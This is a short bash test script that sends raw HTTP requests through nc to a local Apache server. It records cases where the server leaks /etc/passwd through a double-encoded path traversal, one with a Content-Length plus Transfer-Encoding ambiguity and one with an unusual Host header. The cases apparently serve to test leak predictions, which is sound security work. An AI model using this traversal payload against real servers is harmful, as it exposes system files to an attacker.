#!/bin/bash
set -u
DIR=test_fp
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

TARGET="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"

# fp_case <name> <builder...> — runs the raw request stream and asserts the
# conservative no-leak expectation. Every case here documents a prediction that
# is WRONG: Apache leaks where a reasonable analyst would expect no leak
# (false positive). These intentionally FAIL the assertion.
fp_case() {
    local name="$1"; shift
    local log="$DIR/$name.log"
    { "$@"; } | tee "$DIR/$name.req" | nc localhost "$PORT" > "$log" 2>&1
    check "$name" "$log" no
}

echo "== 1. Surprise leak: CL+TE ambiguity on GET is not rejected =="
fp_te_cl() { printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 0\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n0\r\n\r\n' "$TARGET" "$PORT"; }
fp_case fp1_te_cl_get_tolerated fp_te_cl

echo "== 2. Surprise leak: Host header without space after colon is tolerated =="
fp_host_nospace() { printf 'GET %s HTTP/1.1\r\nHost:localhost:%s\r\nConnection: close\r\n\r\n' "$TARGET" "$PORT"; }
fp_case fp2_host_no_space_tolerated fp_host_nospace

finish